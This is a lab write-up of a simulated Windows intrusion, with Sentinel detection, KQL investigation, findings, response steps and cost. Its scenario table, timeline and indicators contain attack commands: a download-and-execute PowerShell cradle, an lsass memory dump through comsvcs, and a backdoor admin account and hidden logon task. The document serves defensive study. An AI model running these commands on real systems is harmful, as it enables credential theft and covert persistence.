# Attack Chain and Investigation

This document describes the attack chain that I ran, how Sentinel detected it, and how I investigated it. It also has the findings, the response plan, and the cost. [Attack Simulation](attack-simulation.md) has the setup, the full commands, and the cleanup. All queries in this document are also in [`hunting/`](../hunting/) as `.kql` files.

## 1. Attack chain

### 1.1 Scenario

One attacker runs a complete intrusion from one PowerShell window, in 4 phases:

1. **Foothold:** The attacker runs an encoded PowerShell command.
2. **Discovery:** The attacker downloads a recon tool (SharpHound) and runs it in memory.
3. **Credential theft:** The attacker dumps the memory of `lsass.exe` to steal password hashes.
4. **Persistence:** The attacker makes a backdoor admin account and a logon task.

| Time (UTC) | Action | ATT&CK |
|---|---|---|
| 06:46:44 | **Phase 1.** `Invoke-AtomicTest T1059.001 -TestNumbers 17`: `cmd.exe` starts `powershell.exe -e <Base64>` | T1059.001, T1027 |
| 06:46:51 | **Phase 2.** `Invoke-AtomicTest T1059.001 -TestNumbers 3`: `IEX (New-Object Net.WebClient).DownloadString('…/SharpHound.ps1')` | T1059.001, T1105 |
| 06:47:07 | **Phase 3.** `Invoke-AtomicTest T1003.001 -TestNumbers 2`: `rundll32.exe comsvcs.dll MiniDump <lsass PID> <file> full` | T1003.001 |
| 06:47:19 | **Phase 4a.** `net user svc-helpdesk * /add` | T1136.001 |
| 06:47:31 | **Phase 4b.** `net localgroup Administrators svc-helpdesk /add` | T1098 |
| 06:47:31 | **Phase 4c.** `schtasks /create /tn "WindowsHealthCheck" /tr "powershell.exe -NoProfile -WindowStyle Hidden …" /sc onlogon /f` | T1053.005 |

Chain window: 2026-11-27 06:46:31 to 06:49:14.

Defender real-time protection was off in the VM, so that the techniques could run. SharpHound stopped early, because the VM has no domain. The download and the in-memory run still happened.

### 1.2 Run history

| Run | Window | Result |
|---|---|---|
| 1 | 02:50:07–02:50:56 | **Not valid.** Phases 1–3 were detected. Phase 4 made no alerts, because a backdoor account and task from an earlier test were still on the host (section 2, steps 1–3). |
| — | 03:11:47–03:12:01 | Cleanup: the task was deleted (4699), the account was removed from Administrators (4733), and the account was deleted (4726). |
| 2 | 06:46:31–06:49:14 | **Valid.** The rest of this document uses run 2. |

### 1.3 Detection

| Phase | Rule | Defender incident | Time to alert |
|---|---|---|---|
| 1. Foothold | Encoded PowerShell command | 23 (and duplicate 25) | 7 min 51 s |
| 2. Discovery | PowerShell download cradle | 19 | 7 min 30 s |
| 3. Credential theft | LSASS memory dump | 24 (and duplicate 26) | 7 min 38 s |
| 3. Credential theft | Memory dump file written | 22 | 7 min 25 s |
| 4a. New account | New local account created | 21 | 7 min 01 s |
| 4b. Admin rights | User added to local Administrators | 18 | 6 min 46 s |
| 4c. Logon task | Scheduled task created | 20 | 6 min 52 s |

Every phase made an incident in about 7 minutes. The rules run every 5 minutes, and log data arrives 1–3 minutes after the event, so this delay is expected. Phase 3 was caught by 2 separate signals: the `comsvcs` command line and the dump file.

![The incident list in the Defender portal](../img/01-incidents.png)

*Figure 1. The incident list. The portal shows local time (UTC+8), so 2:54 PM is 06:54 UTC. The list shows 8 of the 9 incidents. The Administrators incident (18) is below this part of the list. The 2 incidents at 2:59 PM are duplicates (Finding 2).*

![Incident 26 with its attack graph](../img/02-incident-26.png)

*Figure 2. Incident 26, an LSASS dump incident. The attack graph links the host `vm-victim01`, the account `labadmin`, the `rundll32.exe` command line, and the `rundll32.exe` file. The first activity is 06:47:07 UTC. This is the second incident for the same event. The first incident is 24.*

The query that confirmed Phase 4:

```kql
SecurityEvent
| where TimeGenerated between (datetime(2026-11-27T06:46:31Z) .. datetime(2026-11-27T06:49:14Z))
| where EventID in (4720, 4732, 4698)
| extend TaskName = extract(@'<Data Name="TaskName">(.*?)</Data>', 1, EventData)
| project TimeGenerated, EventID, Activity, TargetUserName, TargetSid, TaskName
| order by TimeGenerated asc
```

![The Phase 4 query result](../img/04b-phase4-events.png)

*Figure 3. The Phase 4 events: the new account (4720), the member added to Users and to Administrators (4732), and the task `\WindowsHealthCheck` (4698). The last row is a normal Windows Defender task under `\Microsoft\`, which the rule ignores. Times are local (UTC+8).*

---

## 2. Investigation

### Step 1: Which phases made an incident? (run 1)

- **Question:** Did each phase of run 1 make an incident?
- **Query:** The alert list in the Defender portal.
- **Result:** Alerts for Phases 1–3 came at 02:50. No alert came for Phase 4.
- **Decision:** Find out whether Phase 4 ran at all.

### Step 2: Did the Phase 4 commands run?

```kql
SysmonEvent
| where TimeGenerated > datetime(2026-11-27T02:40Z)
| where EventID == 1 and (CommandLine has "svc-helpdesk" or CommandLine has "WindowsHealthCheck")
| project TimeGenerated, CommandLine
```

- **Result:** All 3 commands ran, from 02:50:41 to 02:50:56. Security events arrived from the host at the same time, so the agent worked.
- **Decision:** The commands ran, but no rule fired. Look at what Windows logged for them.

### Step 3: What did Windows log for Phase 4?

```kql
SecurityEvent
| where TimeGenerated between (datetime(2026-11-27T02:40:00Z) .. datetime(2026-11-27T03:00:00Z))
| where EventID in (4720, 4732, 4698, 4702)
| extend TaskName = extract(@'<Data Name="TaskName">(.*?)</Data>', 1, EventData)
| where EventID != 4702 or TaskName == @"\WindowsHealthCheck"
| project TimeGenerated, EventID, Activity, TargetUserName, TaskName
```

- **Result:** There was no 4720, 4732, or 4698. There was one **4702** (task updated) for `\WindowsHealthCheck` at 02:50:56. An earlier test had made the same account and task, and nobody deleted them. So `net user /add` failed, the group already had the account, and `schtasks /f` overwrote the old task.
- **Decision:** Run 1 is not valid. Clean the host and run the chain again. Record the 4702 result as a gap (Finding 1).

![The 4702 record for \WindowsHealthCheck](../img/03b-run1-4702-record.png)

*Figure 4. The only result of the step 3 query: event 4702 (task updated) for `\WindowsHealthCheck` at 10:50:56 AM local time (02:50:56 UTC).*

### Step 4: Is the host clean?

- **Query:** Security events 4699 (task deleted), 4733 (member removed from a group), and 4726 (account deleted) after 03:10.
- **Result:** All 3 events came from 03:11:47 to 03:12:01.
- **Decision:** Run the chain again (run 2).

### Step 5: Which phases made an incident? (run 2)

- **Result:** All 6 steps made an incident (section 1.3).
- **Decision:** Find out if the 9 incidents are one attack or separate events.

### Step 6: Did one actor run all phases?

```kql
SysmonEvent
| where EventID == 1
| where TimeGenerated between (datetime(2026-11-27T06:46:31Z) .. datetime(2026-11-27T06:49:14Z))
| where Computer == "vm-victim01"
| project TimeGenerated, ProcessId, ProcessGuid, ParentProcessGuid, ParentImage, Image, CommandLine
| order by TimeGenerated asc
```

- **Result:** All phases come from one `powershell.exe` (PID 6656), which `explorer.exe` started at 06:46:07.
- **Decision:** Treat the 9 incidents as one attack. Build one timeline.

```mermaid
flowchart LR
    explorer["explorer.exe"] --> ps["powershell.exe<br/>PID 6656<br/>operator window"]
    ps --> cmd["cmd.exe /c powershell -e<br/>PID 4964"]
    cmd --> enc["powershell.exe -e …<br/>PID 6492"]
    ps --> cradle["powershell.exe & { IEX … DownloadString }<br/>PID 820"]
    ps --> wrap["powershell.exe & { rundll32 comsvcs … }<br/>PID 7112"]
    wrap --> rundll["rundll32.exe comsvcs.dll MiniDump<br/>PID 5916"]
    ps --> netu["net.exe user /add<br/>PID 380"]
    netu --> net1u["net1.exe<br/>PID 1372"]
    ps --> netg["net.exe localgroup /add<br/>PID 5408"]
    netg --> net1g["net1.exe<br/>PID 6024"]
    ps --> st["schtasks.exe /create<br/>PID 340"]

    enc -.- p1(["Phase 1"])
    cradle -.- p2(["Phase 2"])
    rundll -.- p3(["Phase 3"])
    net1u -.- p4a(["Phase 4a"])
    net1g -.- p4b(["Phase 4b"])
    st -.- p4c(["Phase 4c"])
```

`Invoke-AtomicTest` also starts `HOSTNAME.EXE` and `whoami.exe` before each test. These are checks that the tool makes, not attacker actions. The tree leaves them out.

### Step 7: What else did the attack touch?

This query joins all sources into one list, in time order:

```kql
let Start = datetime(2026-11-27T06:46:31Z);
let End = datetime(2026-11-27T06:49:14Z);
let HostName = "vm-victim01";
union
  ( SecurityEvent
    | where EventID in (4688, 4720, 4732, 4698)
    | extend Source = "Security", Detail = strcat(tostring(EventID), " ", Activity) ),
  ( SysmonEvent
    | where EventID in (1, 3, 10, 11, 13, 22)
    | extend Source = "Sysmon", Detail = coalesce(CommandLine, TargetFilename, TargetObject, QueryName, DestinationIp) ),
  ( Event
    | where Source == "Microsoft-Windows-PowerShell" and EventID == 4104
    | extend Source = "PowerShell", Detail = substring(RenderedDescription, 0, 140) )
| where TimeGenerated between (Start .. End) and Computer == HostName
| project TimeGenerated, Source, EventID, Detail
| order by TimeGenerated asc
```

The full result is in [`data/timeline.csv`](../data/timeline.csv). Its times are local (UTC+8). Most rows are PowerShell 4104 script blocks from the Atomic Red Team framework. The important rows are:

| UTC | Source | Event |
|---|---|---|
| 06:46:07 | Sysmon 1 | `explorer.exe` starts `powershell.exe` (PID 6656). This is the operator window. |
| 06:46:44 | Sysmon 1 | **Phase 1.** `cmd.exe /c powershell.exe -e JgAgACgAZwBjAG0A…`, then `powershell.exe -e …` (PID 6492). |
| 06:46:51 | Sysmon 1 | **Phase 2.** `powershell.exe & {… IEX (New-Object Net.WebClient).DownloadString(…SharpHound.ps1)}` (PID 820). |
| 06:46:53 | Sysmon 22, 3 | DNS lookup of `raw.githubusercontent.com` and a connection to 185.199.109.133:443. |
| 06:46:54 | Sysmon 22 | DNS lookup of `_ldap._tcp.dc._msdcs.vm-victim01`. SharpHound looks for a domain controller. |
| 06:47:07 | Sysmon 1 | **Phase 3.** `rundll32.exe comsvcs.dll MiniDump 716 …\lsass-comsvcs.dmp full`. 716 is the LSASS process ID. |
| 06:47:07 | Sysmon 11 | `rundll32.exe` writes `…\Temp\2\lsass-comsvcs.dmp`. |
| 06:47:08 | Sysmon 1 | The test cleanup deletes the dump file. |
| 06:47:31 | Security 4720 | **Phase 4a.** The account `svc-helpdesk` is created. |
| 06:47:31 | Security 4732 | `net user` adds the account to Users. The Administrators rule ignores this. |
| 06:47:31 | Security 4732 | **Phase 4b.** The account is added to Administrators. |
| 06:47:31 | Security 4698 | **Phase 4c.** The task `\WindowsHealthCheck` is created. |
| 06:48:14 | Security 4698 | Windows makes a Defender scheduled scan task. This is normal activity. |
| 06:54:17–06:54:45 | Sentinel | Incidents 18–24. |
| 06:59:34–06:59:43 | Sentinel | Incidents 25 and 26, duplicates. |

- **Result:** Outside the alerts, the attack made 1 outbound connection (to GitHub) and 1 failed domain controller lookup. It wrote 1 dump file, and the test cleanup deleted it. It made no Run key changes. The 5 registry events in the window came from a Defender signature update.
- **Decision:** No other host was involved. The scope is 1 host, 1 attacker account (`labadmin`), and 1 backdoor account (`svc-helpdesk`).

### Step 8: Why did 2 rules make 2 incidents for 1 event?

- **Result:** The look-back (10 minutes) is longer than the schedule (5 minutes), so each event falls in 2 runs. For 5 rules, alert grouping put both alerts into 1 incident. For the encoded PowerShell rule and the LSASS rule, the second alert made a new incident. Only these 2 rules map a Process entity.
- **Decision:** Record this as Finding 2.

### Indicators

| Type | Value | Note |
|---|---|---|
| Command line | `powershell.exe -e JgAgACgAZwBjAG0AIAAoACcAaQBlAHsAMAB9ACcA…` | Phase 1, encoded command |
| Code pattern | `IEX (New-Object Net.WebClient).DownloadString(...)` | Phase 2, download cradle |
| URL host | `raw.githubusercontent.com` (185.199.109.133:443), path `…/SharpHound.ps1` | Phase 2, tool download |
| DNS query | `_ldap._tcp.dc._msdcs.vm-victim01` from `powershell.exe` | Phase 2, domain controller search |
| Command line | `rundll32.exe C:\windows\System32\comsvcs.dll MiniDump 716 …\lsass-comsvcs.dmp full` | Phase 3, LSASS dump |
| File | `C:\Users\labadmin\AppData\Local\Temp\2\lsass-comsvcs.dmp` | Phase 3, dump output |
| Account | `svc-helpdesk`, SID `S-1-5-21-…-1002` | Phase 4. The name imitates a service account. |
| Scheduled task | `\WindowsHealthCheck`, trigger: at logon, action: `powershell.exe -NoProfile -WindowStyle Hidden …` | Phase 4, persistence |

---

## 3. Findings

### Finding 1: The task rule misses an overwritten task

**Severity:** Medium

In run 1, `schtasks /create /f` overwrote a task that was already there. Windows logged **4702** (task updated), not 4698 (task created). The scheduled task rule watches only 4698, so it did not alert. An attacker can change an existing task to run their code and stay hidden from this rule.

- **Fix (planned):** Add event 4702 to the scheduled task rule. Check that the host is clean before each test.

### Finding 2: Two rules make 2 incidents for 1 event

**Severity:** Low

The encoded PowerShell rule and the LSASS rule made a second incident 5 minutes after the first, for the same event. These are the only rules that map a Process entity. The likely cause is that the Process entity does not match between the 2 alerts, so "all entities match" fails. This cause is not confirmed.

- **Fix (planned):** Group by selected entities (Host and Account) in these 2 rules. Or remove the Process entity and keep the command line as a custom detail.

### Finding 3: One attack made 9 separate incidents

**Severity:** Medium

Sentinel groups alerts only inside one rule. Each rule made its own incident, so one intrusion showed as 9 incidents (7 without the duplicates). Neither the Fusion rule nor the Defender XDR correlation joined them, although all 9 share the same host and account. I had to link them by hand with the process tree and the timeline. In a real SOC, 9 tickets for one attack can go to different analysts. Then nobody sees the full chain.

- **Fix (planned):** Add a correlation rule that alerts when 3 or more of these rules fire on the same host within 1 hour.

### Finding 4: Most of the data volume is a log that no rule uses

**Severity:** Low (cost)

In the chain window, PowerShell event 4103 (module logging) made 32.2 MB of the 39.6 MB total (81%). No rule reads event 4103. Section 5 has the details.

- **Fix (planned):** Drop event 4103 in `dcr-sysmon-powershell`. Keep 4104. First, make sure that no hunting query needs 4103.

---

## 4. Response plan

A real responder would do these steps. In the lab, I did only the cleanup and closed the incidents.

**Contain:**

1. Isolate `vm-victim01` from the network. In Azure, apply a network security group rule that denies all traffic, except from the responder.
2. Disable the `svc-helpdesk` account at once. Then nobody can use the backdoor while you collect evidence.
3. Take a disk snapshot of the VM for forensics, before you change more on the host.

**Remove:**

4. Delete the `\WindowsHealthCheck` task, remove `svc-helpdesk` from Administrators, and delete the account.
5. Search the host for other persistence: other scheduled tasks, services, Run keys, and other new local accounts in the last 30 days.
6. Delete any `.dmp` file that is left. A real attacker copies the file off the host first.

**Recover:**

7. Reset the password of every account that signed in to the host. The LSASS dump exposed their hashes. In a domain, also reset the service accounts and check for Kerberos ticket misuse.
8. Rebuild the host from a known clean image, or restore the `pre-attack` snapshot. Do not trust a host after an admin-level compromise.
9. Turn Defender real-time protection and tamper protection back on.

**Scope:**

10. Hunt for the indicators on all other hosts: the encoded command, the `comsvcs` MiniDump command line, the `svc-helpdesk` account name, the `\WindowsHealthCheck` task name, and connections to the SharpHound URL.

**Done in the lab:** The cleanup finished at 07:07:15: the task was deleted (4699), the account was removed from Administrators (4733), and the account was deleted (4726). I closed incidents 18–26 as Benign positive, Suspicious but expected.

---

## 5. Cost

| Scope | Data | Volume |
|---|---|---|
| Chain window (06:46:31–06:49:14) | PowerShell 4103 | 32.2 MB (8,822 rows) |
| | PowerShell 4104 | 7.0 MB (243 rows) |
| | Sysmon | 0.2 MB (49 rows) |
| | Windows Defender | 0.01 MB (4 rows) |
| | `SecurityEvent` | 0.3 MB (272 rows) |
| | **Total** | **about 39.6 MB (0.04 GB)** |
| Last 7 days, all tests | `Event` | 0.185 GB |
| | `SecurityEvent` | 0.011 GB |
| | **Total** | **0.196 GB** |

The chain volume comes from `_BilledSize` on the rows in the chain window. The 7-day total comes from the `Usage` table. The daily cap is 1 GB, so one run of the chain used about 4% of it.

Other cost controls:

- One resource group for all lab resources.
- A budget alert and a 1 GB daily cap on the workspace.
- Daily auto-shutdown of the VM, and deallocation between sessions.
- Incremental snapshots, which store only the changed blocks.
